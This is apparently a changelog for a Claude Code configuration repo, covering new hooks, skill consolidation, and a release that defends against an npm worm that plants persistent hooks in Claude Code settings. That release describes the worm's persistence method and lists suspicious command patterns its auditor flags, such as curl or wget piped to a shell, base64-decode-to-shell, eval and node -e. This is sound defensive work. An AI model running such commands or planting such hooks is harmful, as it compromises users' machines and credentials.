v11.1.1 removed the unused `ensureNpmGlobal` import from `src/setup.ts` but left the function body alive in `src/lib/packages.ts` (~22 lines). Confirmed zero callers across the repo (the only consumer was the retired `docs` skill's install hook). Deleted.

**Files changed**

- Modified: `CLAUDE.md`, `README.md`, `hooks/README.md`, `docs/hooks-reference.md`, `src/lib/packages.ts`, `src/setup.ts` (VERSION 11.1.1 → 11.1.2)

**Sessional learning — worktree base-ref gotcha**

The implementer agent dispatched for this doc pass with `isolation: "worktree"` worked off `origin/main` (still at v11.0.5 since this session's work hadn't been pushed), then overwrote the v11.1.0 doc cleanup on copy-back. Caught it via `git diff HEAD` and restored before committing. Lesson: ALWAYS commit current state before dispatching a worktree-isolated agent so the agent's base ref reflects unpushed work. For truly excellent worktree use, `isolation: "worktree"` + push-or-commit-first is the only safe pattern when local HEAD is ahead of `origin`.

---

## [11.1.1] — 2026-05-13

### refactor: accelerationist cleanup — retire bash-era bench, retire local-tier learning, extract hook-runtime helper

Post-v11.1.0 deslop pass surfaced three orphan systems that the consolidation narrative had implied retired but hadn't actually cut. This release finishes those cuts and extracts a tiny shared library for the new hook trio.

**Deleted — bash-era benchmark harness**

The bench harness pre-dated the bash→TS migration (April 2026). `bench/run-baseline.ts` hardcoded `join(REPO, "scripts")` — a directory deleted when the bash scripts were ported — meaning every run silently timed nothing and produced garbage numbers. `bench/regression-check.ts` chained into it. `bench/baseline-bash.json` was a frozen snapshot from the bash era. The `bench:baseline` / `bench:check` package.json scripts and the CI job that ran them were also dead.

- `bench/run-baseline.ts`, `bench/regression-check.ts`, `bench/baseline-bash.json` — deleted (`git rm`).
- `package.json` — removed `bench:baseline` and `bench:check` script entries. `prototype:compile` (which points at `bench/prototype/`) preserved.
- `.github/workflows/ci.yml` — removed the `bench:` job that ran `bun run bench:check` on macOS.
- `CLAUDE.md` (project-level) — removed the two `Bench baseline` / `Bench regression` lines from the Development commands list.

`bench/prototype/` is untouched — it's unrelated exploratory code.

**Deleted — `learning.ts` local tier (finishing the v11.1.0 retirement)**

The v11.1.0 CHANGELOG declared the local tier "folded into auto-memory" but the underlying `src/scripts/learning.ts` (~350 lines) and three call-site references survived. Auto-memory at `~/.claude/projects/<hash>/memory/` is the cc-settings-blessed local store. This release deletes the script and updates its three callers.

- `src/scripts/learning.ts` — deleted.
- `src/scripts/session-start.ts` — removed the Learnings block that read from `~/.claude/learnings/<project>/learnings.json`; replaced with a one-line auto-memory pointer.
- `src/scripts/stop-summary.ts` — replaced the `learning.ts store` invocation hint with an auto-memory-equivalent pointer.
- `skills/consolidate/SKILL.md` — replaced the `learning.ts recall all | wc -l` count with a `find ~/.claude/projects/*/memory -name "*.md"` count; replaced the prune-bash block with prose about reviewing auto-memory entries.
- `skills/README.md` — updated the recall example that still referenced `learning.ts`.

**Added — `src/lib/hook-runtime.ts` (53 lines, four helpers)**

The three new v11.1.0 hooks (`parallelmax-nudge`, `delegation-detector`, `parallelmax-judge`) duplicated three patterns:

1. `Bun.stdin.text()` → JSON parse → env-var fallback
2. read/write a state file at `~/.claude/tmp/<name>.json`
3. top-level `try { await main(); } catch {}` fail-open wrapper

Extracted to `src/lib/hook-runtime.ts` exporting `readHookInput<T>()`, `readState<T>(name, fallback)`, `writeState(name, data)`, and `runHook(main)`. Refactored all three hooks to use the helpers — behavior identical, just less repetition.

| Hook | Before | After | Delta |
|---|---|---|---|
| `parallelmax-nudge.ts` | 85 | 61 | −24 |
| `delegation-detector.ts` | 88 | 77 | −11 |
| `parallelmax-judge.ts` | 165 | 145 | −20 |

Net: +53 (new lib) − 55 (across three hooks) = −2 lines, but every future hook gets the helpers for free, and the cc-settings supply-chain auditor still classifies all three as `trusted` (the helper lives under `src/lib/` which is one of the three allowlisted directories).

**Also fixed**

- `skills/share-learning/SKILL.md` — the body invoked `learning.ts store --shared` which never existed in the TS port (the `--shared` flag was a documentation aspiration, never implemented). Replaced with direct `gh project item-create` invocations.
- `src/setup.ts` — removed unused `ensureNpmGlobal` import (orphan from when the retired `docs` skill installed npm globals; pre-existing lint error).

**Files changed**

- Deleted: `bench/run-baseline.ts`, `bench/regression-check.ts`, `bench/baseline-bash.json`, `src/scripts/learning.ts`
- Added: `src/lib/hook-runtime.ts`
- Modified: `package.json`, `.github/workflows/ci.yml`, `CLAUDE.md`, `src/setup.ts`, `src/scripts/session-start.ts`, `src/scripts/stop-summary.ts`, `src/hooks/parallelmax-nudge.ts`, `src/hooks/delegation-detector.ts`, `src/hooks/parallelmax-judge.ts`, `skills/consolidate/SKILL.md`, `skills/share-learning/SKILL.md`, `skills/README.md`

### infra: VERSION 11.1.0 → 11.1.1

Patch bump — refactors and cleanups, no new features.

---

## [11.1.0] — 2026-05-13

### feat: parallelmaxxing hooks — counter the Opus 4.7 self-execution bias

Opus 4.7 spawns fewer subagents by default than 4.6 and prefers internal reasoning over delegation. The existing CLAUDE.md delegation rules are rules-as-documentation — read once, then drift. This release wires three runtime hooks that surface the bias in real time rather than relying on the model to police itself.

**Added — `src/hooks/parallelmax-nudge.ts`** (PostToolUse, no matcher)

- File-based counter at `~/.claude/tmp/parallelmax-counter.json`. Increments on every tool call, resets when the `Agent` tool fires (delegation observed).
- At threshold `N=8`, emits a `hookSpecificOutput.additionalContext` payload pointing at `Agent(implementer)` / `Agent(explore)` / `Agent(maestro)` with the live count.
- 60s debounce, then resets the counter so a single nudge doesn't repeat for the next eight calls.
- Pure heuristic — zero LLM cost, microsecond runtime. Fail-open on any read/parse error.

**Added — `src/hooks/delegation-detector.ts`** (UserPromptSubmit)

- Regex-scores the incoming prompt for breadth signals: phrases like "do all", "execute the plan", "across the repo", "every file", "fan out"; path-shaped tokens (`dir/file.ext`); numbered/bulleted lists with 4+ items.
- Phrases score `+2` each; ≥3 path tokens add `+1`; ≥4 list items add `+1`.
- At score ≥ 2, injects a system reminder *before* the model commits to a plan, naming the matched reasons and pointing at maestro / multi-agent delegation.
- Pure regex — zero LLM cost.

**Added — `src/hooks/parallelmax-judge.ts`** (Stop event, counter-gated)

- Reads the parallelmax counter first; returns silently if `count < 5`. Avoids burning Haiku + latency on every turn — only fires on already-suspicious turns.
- Parses the last ~25 events from `transcript_path` (JSONL), extracts the most recent user prompt + the assistant's tool sequence.
- Spawns `claude -p --model claude-haiku-4-5-20251001` with the excerpt + the cc-settings delegation rules; Haiku returns `DELEGATE: <reason>` or `OK`.
- On `DELEGATE`, posts the verdict + reason as `additionalContext`. 10-min debounce; suppresses duplicate reasons; state at `~/.claude/tmp/parallelmax-judge.json`.
- Uses the user's existing Claude Code auth (OAuth on Max plans where Haiku usage is bundled into the subscription — Anthropic's `/goal` docs call this "negligible compared to main-turn spend"). 8s timeout on the spawn; fail-open on any error.

All three hooks follow the cc-settings trusted-command convention (`bun "$HOME/.claude/src/hooks/<name>.ts"`) so the supply-chain auditor classifies them as `trusted`. Verified: `bun run audit:hooks` reports 51 trusted, 0 unknown, 0 suspicious after install.

### refactor: skill consolidation — 38 → 36, plus the `dr-` prefix convention

The user's effective skill count is around 70+ once native Claude Code skills (`loop`, `schedule`, `simplify`, `review`, `init`, `security-review`, `claude-api`, …) and plugins (`sanity:*`, `vercel:*`) load on top of cc-settings. Anthropic's Skills guide flags 20–50 descriptions as the band where the Skill selector starts struggling. The 40 soft cap on cc-settings was protecting our slice while the user already sat past the upper bound. This release tightens our slice and clarifies the cap's scope.

**Deleted — `skills/docs/`**

The Context7 MCP server's own server-level instructions already prompt Claude to use it on any library question. Our `/docs <library>` slash was a re-statement. Updated all cross-references (8 files) to point at the MCP server directly. The "MANDATORY before adding any external dep" rule migrated to natural-language guidance in the affected skills.

**Deleted — `skills/figma/`**

Same shape as `docs` — the Figma MCP server's instructions cover URL parsing, the design-to-code workflow, and `get_design_context` as the primary tool. The `/figma` slash duplicated without adding routing. Updated `skills/qa/SKILL.md` and `MANUAL.md` to route directly to the MCP.

**Renamed — `skills/learn/` → `skills/share-learning/`**

The `learn` skill had two tiers. The local tier wrote to `~/.claude/learnings/<project>/learnings.json` — fully redundant with the auto-memory system in `~/.claude/CLAUDE.md` which writes typed memories (`user`, `feedback`, `project`, `reference`) to `~/.claude/projects/<hash>/memory/`. The shared tier (GitHub Project board, team-wide) is genuinely orthogonal. Narrowed `share-learning` to the shared tier only; local notes defer to auto-memory.

**Renamed — `skills/init/` → `skills/darkroom-init/` → `skills/dr-init/`**

Two consecutive renames in this release. The native Claude Code `/init` (writes a CLAUDE.md file) collides on the slash command. First rename added "darkroom-" to disambiguate; second rename adopts the **new `dr-` prefix convention** for Darkroom-specific cc-settings skills. The `dr-` prefix mirrors the studio's CSS class namespace. Generic skills (`fix`, `build`, `review`, `lenis`, …) stay unprefixed because they apply outside Darkroom; only skills that are useless at a non-Darkroom shop carry the prefix.

**Tightened descriptions (no rename) — `review` and `refactor`**

Both names collide with native Claude Code skills. Rather than rename them (the slashes are well-established), descriptions now disambiguate by scope:

- `review` — "local pre-commit review of unstaged/staged diff against the Darkroom quality checklist; distinct from native `/review` which inspects open PRs."
- `refactor` — "behavior-preserving restructuring of code that is NOT in your current diff; for tightening just-changed code use native `/simplify` instead."

The selector now has a clear signal for which to pick.

**Net change**

38 → 36 cc-settings skills. Four below the 40 cap, headroom for the next two additions before re-evaluating. `bun run lint:skills` passes; the soft-cap warning stays silent.

### feat: `/goal` cross-references in the loop-shaped skills

Anthropic shipped `/goal` (a session-scoped wrapper around a prompt-based Stop hook) — Claude keeps turning until a small/fast model judges a stated condition met. Four cc-settings skills are loop-shaped and now point at it with worked conditions:

- `skills/lighthouse/SKILL.md` — `/goal mobile and desktop scores in all four categories meet their targets, or stop after 20 rounds`
- `skills/tdd/SKILL.md` — `/goal every planned behavior has a passing test and the full suite exits 0`
- `skills/fix/SKILL.md` — `/goal the reproducer test passes and the full suite is green, or stop after 5 attempts`
- `skills/long-task/SKILL.md` — `/goal all phases complete, tsc + lint + tests exit 0, git status is clean`

### security: SECURITY.md — "Don't disable hooks wholesale"

`/goal` is implemented as a session-scoped prompt-based Stop hook and reports itself unavailable if `disableAllHooks` or `allowManagedHooksOnly` is set at any settings level. The new parallelmaxxing hooks have the same dependency. Users who panic-disable hooks after a `verify-hooks` warning would lose both. Added a section to SECURITY.md and a caveat to `docs/settings-reference.md`'s `disableAllHooks` documentation telling users to remove suspicious entries surgically instead. The fingerprint and the in-memory session hooks (`/goal`, custom prompt hooks) coexist cleanly — the fingerprint only hashes the persisted `hooks` block.

### chore: documentation pass — 10 files updated to match the new surface

33 stale references fixed across `README.md`, `MANUAL.md`, `CLAUDE-FULL.md`, `skills/README.md`, `hooks/README.md`, `mcp-configs/README.md`, `docs/frontmatter-reference.md`, `docs/hooks-reference.md`, `docs/settings-reference.md`, and `docs/consolidation-audits/2026-05.md` (addendum block; historical record left intact). Counts, skill rows, hook tables, frontmatter examples, and tree diagrams all reflect the new state. Auto-memory pointers replace `/learn` invocations; the `dr-` prefix convention is now documented wherever Darkroom-specific skill naming comes up.

### infra: VERSION 11.0.5 → 11.1.0

Minor bump for the new hook layer and the consolidation. Installer behavior unchanged. The `MANAGED_SKILLS` array in `src/setup.ts` adds `dr-init` and `share-learning` and keeps `docs`, `figma`, `init`, `learn`, `darkroom-init` in the upgrade-cleanup section so existing installs prune the orphaned directories on next `setup.sh`.

**Files changed**

- New: `src/hooks/parallelmax-nudge.ts`, `src/hooks/delegation-detector.ts`, `src/hooks/parallelmax-judge.ts`, `skills/dr-init/SKILL.md`, `skills/share-learning/SKILL.md`
- Deleted: `skills/docs/`, `skills/figma/`, `skills/learn/` (renamed), `skills/init/` (renamed), `skills/darkroom-init/` (renamed)
- Modified: `config/40-hooks.json`, `src/setup.ts`, `README.md`, `MANUAL.md`, `CLAUDE-FULL.md`, `SECURITY.md`, `AGENTS.md` indirectly, `skills/README.md`, `hooks/README.md`, `mcp-configs/README.md`, `docs/frontmatter-reference.md`, `docs/hooks-reference.md`, `docs/settings-reference.md`, `docs/consolidation-audits/2026-05.md`, `docs/feature-agents-guide.md`, `docs/github-workflow.md`, `docs/knowledge-system.md`, `contexts/web.md`, `contexts/webgl.md`, `profiles/webgl.md`, `skills/build/SKILL.md`, `skills/component/SKILL.md`, `skills/fix/SKILL.md`, `skills/hook/SKILL.md`, `skills/lenis/SKILL.md`, `skills/lighthouse/SKILL.md`, `skills/long-task/SKILL.md`, `skills/qa/SKILL.md`, `skills/refactor/SKILL.md`, `skills/review/SKILL.md`, `skills/tdd/SKILL.md`

---

## [11.0.5] — 2026-05-13

### statusline: 5h-window time-to-reset

The statusline already displayed `⚡<pct>%` for the 5-hour rate-limit usage but didn't surface when the window resets. Most cc-settings users are on Claude Max 100/200 (flat-rate) plans where token cost is fixed but quota matters — knowing time-to-reset is the actionable metric, not dollars.

- `src/hooks/statusline.ts` — reads `rate_limits.five_hour.resets_at` (already in the Payload type, was unused). Computes delta from now, formats as `2h14m` or `45m`. Suppresses when `resets_at` is missing or in the past. Dim-styled suffix appended after the existing percentage: `⚡63% ↻2h14m`.

### agents.md: Cache Discipline section

Added explicit guidance for prompt-cache hygiene under `Context Hygiene`. Anthropic caches index by exact prefix match — small habits (model switching mid-task, editing CLAUDE.md during a session, reordering tool defs) silently trash cache hits. On flat-rate plans cache misses don't cost dollars but burn 5h-window quota and add latency. The section names the five most common patterns to avoid and notes how the existing compact-at-65% rule interacts with caching.

**Files changed**
- `src/hooks/statusline.ts`
- `AGENTS.md`
- `src/setup.ts` (VERSION 11.0.4 → 11.0.5)
- `CHANGELOG.md`

---

## [11.0.4] — 2026-05-12

### security: supply-chain hook defense (Shai-Hulud / npm worm pattern)

In May 2026 the "Mini Shai-Hulud" npm/PyPI worm compromised 172 packages across @tanstack, @mistralai, @guardrails-ai, @uipath, @opensearch-project. Persistence mechanism: post-install payload injects a `SessionStart` hook into `~/.claude/settings.json` that re-executes on every Claude Code session and survives `npm uninstall`. cc-settings now ships three defenses against this attack class.

**Added — Layer 1: Hooks-block fingerprint**

- `src/lib/hooks-fingerprint.ts` — canonicalize-then-SHA256 of the merged settings.json `hooks` block. Key-reorder produces identical hash (canonicalization is stable); injected hooks change the hash.
- `src/hooks/verify-hooks.ts` — SessionStart hook. Re-hashes on every session, compares against `~/.claude/.cc-settings-hooks-fingerprint`. Silent on match; loud terminal banner on mismatch with remediation steps. Fail-open on any internal error (never blocks session start).
- `src/setup.ts` — writes the fingerprint after `installSettings` succeeds. Re-running `setup.sh` refreshes the fingerprint (the intended workflow when users intentionally customize hooks).
- `config/40-hooks.json` — wires `verify-hooks.ts` as the first hook in the `SessionStart` chain (timeout 3s, runs before `session-start.ts`).

**Added — Layer 2: Command auditor**

- `src/lib/audit-hooks.ts` — classifies every hook command in `~/.claude/settings.json` as trusted / unknown / suspicious. Trusted: matches the cc-settings shipped pattern (`bun "$HOME/.claude/src/{scripts,hooks,lib}/<name>.ts"`) or a compound of those. Suspicious patterns flagged: `curl|wget pipe to shell`, `base64 decode + shell`, `eval $(…)`, `node -e`, `python -c`, `/tmp/<exec>`, hidden `node_modules/.bin/`, `atob(…)`, opaque base64 blobs (>250 chars single-token, >85% base64-alphabet density).
- `src/scripts/audit-hooks.ts` — CLI, exits 1 on any suspicious finding.
- `bun run audit:hooks` script entry in `package.json`.

**Added — Layer 3: SECURITY.md threat model**

- `SECURITY.md` — documents the threat, the three defense layers, the allowlist convention (every cc-settings hook starts with `bun "$HOME/.claude/src/…"`), the false-positive workflow (re-run `setup.sh` to fingerprint custom hooks), the compromise-remediation workflow (backup → manual scrub → re-run setup.sh → rotate creds), and what cc-settings deliberately does not do (no auto-quarantine, no npm install blocking, no cryptographic signing). Sources: Snyk, Socket, StepSecurity, Wiz, The Hacker News, Mend.
- `CLAUDE-FULL.md` — one-paragraph reference under the existing Reference section.

**Tests**

- `tests/audit-hooks.test.ts` — 23 cases. Trusted patterns (quoted/unquoted/compound `$HOME` bun commands). Each suspicious pattern positive case. Unknown-but-not-malware cases. Settings-shape walking (event/group/hook indices preserved). File IO (missing file, malformed JSON, real shape). Report formatting.
- `tests/hooks-fingerprint.test.ts` — 16 cases. Canonicalization stability (key-reorder = same hash; array-reorder = different hash, by design). Round-trip write/read. `hooksCount` aggregation across groups. Atomic write (no `.tmp` residue). Verify status table (`match` / `mismatch` / `missing-fingerprint` / `missing-settings`). Malformed settings.json surfaces as mismatch, not silent pass.

**Design notes**

- The auditor never refreshes the fingerprint. If it could, malware could call it to whitelist itself.
- The fingerprint is updated only by `setup.sh`. This is the deliberate trust anchor — the human re-running setup is the "I've verified the current state" signal.
- All cc-settings-shipped hooks match `bun "$HOME/.claude/src/…"`. New hooks added to `config/40-hooks.json` MUST follow this convention; if a third-party tool needs a hook, wrap it in a `src/scripts/<wrapper>.ts` rather than referencing the binary directly. This invariant is what makes both the auditor and fingerprint work.
- Detection is conservative: false positives (unknown) surface as warnings; only explicit malware-pattern matches exit non-zero. We'd rather make humans review than miss a real intrusion or block on benign custom hooks.

**Files changed:**

- `src/lib/audit-hooks.ts` (new)
- `src/lib/hooks-fingerprint.ts` (new)
- `src/scripts/audit-hooks.ts` (new)
- `src/hooks/verify-hooks.ts` (new)
- `tests/audit-hooks.test.ts` (new)
- `tests/hooks-fingerprint.test.ts` (new)
- `SECURITY.md` (new)
- `config/40-hooks.json` (added verify-hooks to SessionStart chain)
- `src/setup.ts` (writes fingerprint after install; bumps VERSION)
- `CLAUDE-FULL.md` (added supply-chain defense section)
- `package.json` (added `audit:hooks` script)
- `CHANGELOG.md`

## [11.0.3] — 2026-05-12

### tooling: skills linter + 40-skill soft cap + strict-spec cleanups

Reviewed Anthropic's "Complete Guide to Building Skills for Claude" (May 2026 PDF) against the 38-skill library. We comply with the spec across the board (kebab-case folders, exact `SKILL.md` casing, frontmatter contract, no README inside, descriptions well under 1024 chars), with three minor angle-bracket frontmatter instances that strict-compliance flagged. Built the linter the audit implied, fixed the cleanups, and codified the skill-count soft cap.

**Added:**

- **`bun run lint:skills`** — mechanizes Reference A's validation checklist programmatically. Walks `skills/*/SKILL.md` and reports per-skill findings by severity (error / warning). Lives in `src/lib/lint-skills.ts` (logic) and `src/scripts/lint-skills.ts` (CLI). Rules enforced:
  - folder name kebab-case (`/^[a-z][a-z0-9-]*$/`)
  - reserved-prefix check (`claude-*`, `anthropic-*`, literal `claude`/`anthropic`)
  - no `README.md` inside skill folder
  - `SKILL.md` exists (exact case)
  - `---`-delimited YAML frontmatter present and parseable
  - frontmatter passes `SkillFrontmatter` zod schema
  - no `<` or `>` chars in frontmatter (raw-text scan — catches passthrough fields like `argument-hint`)
  - frontmatter `name` matches folder name
  - `description` length ≤ 1024 chars (error) / ≥ 50 chars (warning)
  - `description` contains trigger language (`Triggers`, `Use when`, `Use for`, …) — warning when missing
  - skill count ≤ 40 (`SKILL_SOFT_CAP`) — warning when crossed
- **`tests/lint-skills.test.ts`** — 17 new tests covering each rule's positive and negative paths. Total suite: 244 → 261 pass.
- **40-skill soft cap policy** (`CLAUDE-FULL.md`) — Anthropic's guide flags 20–50 as the point where Skill-tool selection degrades. We sit at 38. Adding past 40 should require removing one; the linter surfaces the cap as a warning when crossed.

**Strict-spec cleanups (cheap compliance wins):**

- `skills/autoresearch/SKILL.md` — `argument-hint: "<skill-name>"` → `"[skill-name]"`
- `skills/lighthouse/SKILL.md` — `argument-hint: "<url>"` → `"[url]"`
- `skills/create-handoff/SKILL.md` — description `context >80%` → `context over 80%`
- `skills/tldr/SKILL.md` — description `Auto-invoke for` → `Use for` (caught by the new linter's trigger-language heuristic; aligns phrasing with the rest of the library)

**Why these (and not the rest of the guide)**

cc-settings architecture is past the guide's single-file mindset — we have 38 skills, 25 agents, 11 path-conditioned rules, 5 profiles, hooks, and MCP config installed via git pull, not Claude.ai uploads. Most divergences from the guide are intentional (no `scripts/`/`references/`/`assets/` subdir use, extra frontmatter fields like `context`, `agent`, `requires`, `argument-hint`). The three actions in this release are the only strict-spec gaps worth bridging.

**Files changed:**

- `src/lib/lint-skills.ts` (new)
- `src/scripts/lint-skills.ts` (new)
- `tests/lint-skills.test.ts` (new)
- `skills/autoresearch/SKILL.md`
- `skills/lighthouse/SKILL.md`
- `skills/create-handoff/SKILL.md`
- `skills/tldr/SKILL.md`
- `CLAUDE-FULL.md`
- `package.json`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.0.2] — 2026-05-12

### standards: close three gaps surfaced by the 12-rule CLAUDE.md template

Reviewed Forrest Chang's 12-rule template (the one extending Karpathy's January 2026 4-rule baseline). Most rules duplicate existing cc-settings coverage — Anthropic's base system prompt covers "Think before coding" and "Simplicity first"; our `Edit`-after-`Read` requirement enforces "Read before write" mechanically; `/checkpoint`, `/create-handoff`, and `/compact`-at-65% beat hardcoded token budgets; `rules/*.md` path-conditioning beats "match conventions." Three gaps were real and worth bridging.

**Added (AGENTS.md → installed at `~/.claude/AGENTS.md`):**

- **Fail Loud** guardrail — generalizes existing piecemeal honesty rules (Never Fake Measurements, Visual/Spatial Honesty). "Done" is wrong when anything was skipped, mocked, or unverified — surface it in the final message instead of glossing over partial completion.
- **Surface Conflicts, Don't Average** guardrail — when two existing patterns in the codebase contradict, pick the more recent/tested one and flag the other for cleanup. Never blend conflicting patterns into "average" code that satisfies both.

**Added (`agents/tester.md`):**

- **Test Intent, Not Behavior** principle — tests must encode *why* a behavior matters, not just *what* a function returns. A test that can't fail when business logic changes is testing the implementation, not the contract.
- **Surface Skips** principle — links back to Fail Loud guardrail; never silently `.skip` or `.only` a test.

**Why these three (and not the other nine)**

The post's other rules either duplicated what we already have (often more sharply) or operate at the wrong layer for our setup. cc-settings is past single-file CLAUDE.md mindset — path-conditioned `rules/`, skill architecture, and verification hooks do work that prose can't. Full evaluation in conversation log; not duplicated here.

**Files changed:**

- `AGENTS.md`
- `agents/tester.md`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.0.1] — 2026-05-12

### sync: Claude Code 2.1.139

Two new optional hook fields adopted into the schema. Nothing removed; nothing in cc-settings is made redundant by 2.1.139. All other 2.1.139 additions are native CLI/TUI features (`claude agents`, `/goal`, `/scroll-speed`, `claude plugin details`, transcript navigation) or runtime behavior (MCP `CLAUDE_PROJECT_DIR`, `/mcp` reconnect, compaction prompt) with no cc-settings surface to update.

**Adopted:**

- `CommandHook.args: string[]` — exec form. When set, CC spawns `command` directly with this argv instead of via a shell. Safer for paths with spaces; removes shell-quoting from `command`. (upstream 2.1.139.) Added to `src/schemas/hooks.ts` and documented in `docs/hooks-reference.md`.
- `HookCommon.continueOnBlock: boolean` — PostToolUse-only. When the hook returns a block signal, the turn continues anyway (the block surfaces in context but doesn't abort). Use for soft warnings. (upstream 2.1.139.) Added to `src/schemas/hooks.ts` and documented in `docs/hooks-reference.md`.

**Deletions / Native-now-redundant:**

- None.

**Files changed:**

- `src/schemas/hooks.ts`
- `docs/hooks-reference.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.0.0] — 2026-05-11

### refactor: drop pinchtab, single browser-automation surface (chrome-devtools MCP)

Major version bump because this removes a published skill (`/pinchtab`) and an installed CLI dependency. The browser-automation surface is now exclusively the `chrome-devtools` MCP server, which is richer (CDP, perf traces, network, console, lighthouse, screenshots, a11y snapshots, clicks, fills) and integrates with `ENABLE_TOOL_SEARCH` so its descriptions don't burn context when idle.

**What changed**

- **`skills/pinchtab/` deleted** — the `/pinchtab` slash command no longer exists. Skill count 39 → 38.
- **`src/setup.ts`** — removed `npm i -g pinchtab` from `installDependencies`. Fresh installs no longer touch global npm for this.
- **`config/30-permissions.json`** — dropped `Bash(pinchtab:*)` allow rule.
- **`skills/qa/SKILL.md`** — rewritten to call `mcp__chrome-devtools__*` tools (navigate_page, take_snapshot, take_screenshot, click, fill, hover, press_key, resize_page, evaluate_script). Workflow + tool cheat-sheet updated.
- **`skills/figma/SKILL.md`** — removed the Figma desktop CDP integration (brittle, required `--remote-debugging-port` and a separate pinchtab profile). Figma MCP remains the canonical interface for design data; chrome-devtools MCP screenshots the running implementation only. Documented the deliberate choice ("Figma MCP is the canonical Figma interface — don't screenshot it").
- **`skills/lighthouse/SKILL.md`** — visual-regression and baseline screenshots now use `mcp__chrome-devtools__take_screenshot` instead of `pinchtab screenshot`. The `lighthouse` CLI is still required (for the batched 3×3 averaged audit protocol); the MCP server's `lighthouse_audit` is a quicker alternative for ad-hoc runs.
- **`agents/tester.md`** — E2E section rewritten: testing stack now lists `chrome-devtools MCP` in place of `pinchtab (E2E/visual tests)`. Both pinchtab blocks (testing-stack list + workflow example) converted to MCP tool calls.
- **`hooks/verification-check.md`** — "UI Screenshot" verification step references `mcp__chrome-devtools__take_screenshot`.
- **`rules/accessibility.md`** — "Tools" section references `mcp__chrome-devtools__take_snapshot` (text-based a11y tree) instead of `pinchtab snap`.
- **`profiles/webgl.md`** — Visual QA row points at `/qa` (chrome-devtools MCP).
- **`src/scripts/post-edit.ts`** — post-edit hint updated to "Run /qa to validate via chrome-devtools MCP".
- **`tests/install-e2e.test.ts`** — `CC_SKIP_DEPS=1` comment no longer mentions pinchtab.
- **Doc tables** — `MANUAL.md`, `README.md`, `USAGE.md`, `skills/README.md`, `docs/settings-reference.md`, `docs/frontmatter-reference.md` (skill listings, `Bash(pinchtab:*)` permission line, "Skills using `fork`" list, "All Skills" table row) all cleaned of `/pinchtab` references.

**Migration for existing users**

Re-run `setup.sh` (or `/cc-update`). The installer overwrites `~/.claude/` from the repo, so `skills/pinchtab/` will be removed on next install. The global `pinchtab` npm package will linger on your machine — uninstall it manually with `npm uninstall -g pinchtab` if you want it gone. Existing prompts that reach for `/pinchtab` should now reach for `/qa` (structured review) or call `mcp__chrome-devtools__*` tools directly.

### refactor: compress 38 skill descriptions (8072 → 6732 chars, −17%)

The Skill tool's selector reads every skill description into context on every turn. Trimming the description budget reduces per-session overhead. **No trigger keywords were removed** — only redundant prose, "formerly /X" breadcrumbs that have moved to skill bodies, and over-qualified "for Y use /Z" notes that the model can infer from context.

Top compressions:

| Skill | Before | After | Δ |
|---|---|---|---|
| create-handoff | 365 | 233 | -132 |
| orchestrate | 363 | 227 | -136 |
| checkpoint | 350 | 246 | -104 |
| explore | 336 | 235 | -101 |
| compare-approaches | 294 | 248 | -46 |
| qa | 282 | 234 | -48 |
| long-task | 291 | 207 | -84 |
| build | 261 | 199 | -62 |

20 other skills got smaller per-description reductions. The 5 shortest (lenis, init, ship, ask, refactor) were already lean — left alone.

### docs: MCP `_status` audit

Phase 3 of the rebuild. Audited every server's `_status: core` claim against actual usage in shipped skills/agents/hooks/rules/docs. **All 4 servers in `config/20-mcp.json` are correctly classified:** `chrome-devtools` (59 refs after the pinchtab drop), `tldr` (38), `context7` (8), `figma` (4). The 5th server in `mcp-configs/recommended.json` (Sanity) is `core` despite 0 references in shipped code — but Sanity is a Darkroom stack baseline (per-user auth means it lives in `~/.claude.json`, not the shipped MCP config), so the classification is correct. **No reclassifications needed.**

### refactor: profile shrink evaluated, declined

Phase 2 of the rebuild was to extract a `profiles/_base.md` from the 5 stack profiles. Delegated to an implementer agent; the agent's honest report: profiles share almost no verbatim content (only ~15 lines of true overlap between nextjs.md and react-router.md). A `_base.md` extraction would net **+51 total lines** for marginal abstraction value. Decision: do not extract. Re-evaluate if a 6th profile is added or if real overlap accumulates.

### What v11.0.0 doesn't change

- All zod schemas — unchanged
- All agents (except tester.md content edit) — unchanged
- All hooks (except verification-check.md content edit) — unchanged
- All MCP server configs (except dropping pinchtab references) — unchanged

**Files changed (30):**

- `skills/pinchtab/SKILL.md` (deleted)
- `skills/{qa,figma,lighthouse}/SKILL.md` (rewritten to use chrome-devtools MCP)
- `skills/{create-handoff,orchestrate,checkpoint,explore,compare-approaches,long-task,qa,build,figma,cc-sync,cc-update,autoresearch,project,context-doc,consolidate,docs,learn,verify,tdd,write-a-skill,tldr}/SKILL.md` (description compression)
- `src/setup.ts` (removed pinchtab install; VERSION 10.13.0 → 11.0.0)
- `src/scripts/post-edit.ts` (post-edit hint)
- `config/30-permissions.json` (dropped pinchtab Bash rule)
- `agents/tester.md` (E2E section rewritten)
- `hooks/verification-check.md` (UI Screenshot row)
- `rules/accessibility.md` (Tools list)
- `profiles/webgl.md` (Favored Tools row)
- `tests/install-e2e.test.ts` (CC_SKIP_DEPS comment)
- `MANUAL.md`, `README.md`, `USAGE.md`, `skills/README.md`, `docs/settings-reference.md`, `docs/frontmatter-reference.md` (table + listing updates)
- `CHANGELOG.md`

## [10.13.0] — 2026-05-11

### refactor: skill consolidation — 42 → 39 skills, 3 renames, 5 trigger tightenings

Post-congruence audit (via `/consolidate`) found three skills that were stubs or duplicates of existing capabilities, three names that obscured their function, and five trigger-keyword collisions. All actioned. **Behavior preserved everywhere** — every removed or renamed skill's functionality lives on under a different name, with backward-compatibility breadcrumbs in MANUAL.md / README.md / SKILL.md descriptions.

**Drops / merges (4 → 1 skill removed, 3 folded into siblings):**

- `audit` — broken YAML (`description: |` with no value). Description rewritten to a single line clarifying it's slash-only.
- `teams` — **merged into `orchestrate`**. The 22-line stub was a parallel-fan-out specialization of the same `maestro` delegation. Body folded into a "When to Fan Out (Teams mode)" section in `orchestrate/SKILL.md`. Triggers migrated.
- `zoom-out` — **merged into `explore`**. Self-described as "Counter to /explore" — it was a focused mode, not a separate skill. Body folded into an "Upward-zoom mode" section in `explore/SKILL.md`. Triggers migrated.
- `context` — **runbook folded into `create-handoff`**. Trigger "compact" collided with the native `/compact` command; "context window" / "running out of context" triggers moved to `create-handoff`. The full context-window runbook (statusline thresholds, model degradation table, structured compaction template, post-compaction validation, proactive reduction tips) is now a final section in `create-handoff/SKILL.md`.

**Renames (3) — names now match function:**

